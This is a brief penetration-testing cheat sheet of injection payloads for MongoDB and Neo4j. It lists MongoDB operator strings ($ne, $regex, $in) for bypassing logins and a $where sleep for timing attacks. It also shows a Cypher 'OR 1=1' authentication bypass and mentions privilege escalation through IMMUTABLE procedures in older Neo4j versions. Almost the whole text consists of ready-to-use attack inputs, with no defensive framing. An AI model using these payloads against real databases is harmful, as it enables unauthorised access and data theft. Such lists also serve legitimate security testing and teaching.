# NoSQL & Graph Injection

### MongoDB

```
username[$ne]=admin&password[$ne]=
username[$regex]=^adm&password[$regex]=^pass
{"$where": "sleep(5000)"}
{"username": {"$in": ["admin"]}}
```

### Neo4j / Cypher (CVE-2024-34517)

```cypher
-- Normal
MATCH (u:User) WHERE u.name = 'admin' RETURN u
-- Bypass
MATCH (u:User) WHERE u.name = 'admin' OR 1=1 //--' RETURN u
```

Older Neo4j 5.x (<5.18 / <4.4.26) allowed privilege escalation via IMMUTABLE procedures.

---
